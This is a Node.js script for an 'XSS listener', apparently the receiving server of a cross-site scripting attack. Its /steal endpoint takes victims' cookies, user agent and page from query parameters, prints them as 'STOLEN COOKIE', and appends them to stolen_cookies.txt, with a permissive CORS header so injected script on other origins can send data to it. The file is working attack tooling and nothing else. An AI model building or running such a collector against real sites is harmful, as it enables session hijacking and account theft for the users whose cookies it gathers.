const http = require('http');
const fs = require('fs');

const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://${req.headers.host}`);
  
  if (url.pathname === '/steal') {
    const cookie = url.searchParams.get('c') || url.searchParams.get('cookie');
    const ua = url.searchParams.get('ua');
    const page = url.searchParams.get('p');
    
    console.log('🎯 STOLEN COOKIE:', cookie);
    console.log('   UA:', ua);
    console.log('   Page:', page);
    console.log('   Time:', new Date().toISOString());
    console.log('---');
    
    fs.appendFileSync('stolen_cookies.txt', 
      `[${new Date().toISOString()}] ${cookie}\n`);
    
    res.writeHead(200, { 
      'Content-Type': 'text/plain',
      'Access-Control-Allow-Origin': '*'
    });
    res.end('ok');
  } else {
    res.writeHead(404);
    res.end();
  }
});

server.listen(8001, '127.0.0.1', () => {
  console.log('XSS listener on http://127.0.0.1:8001');
});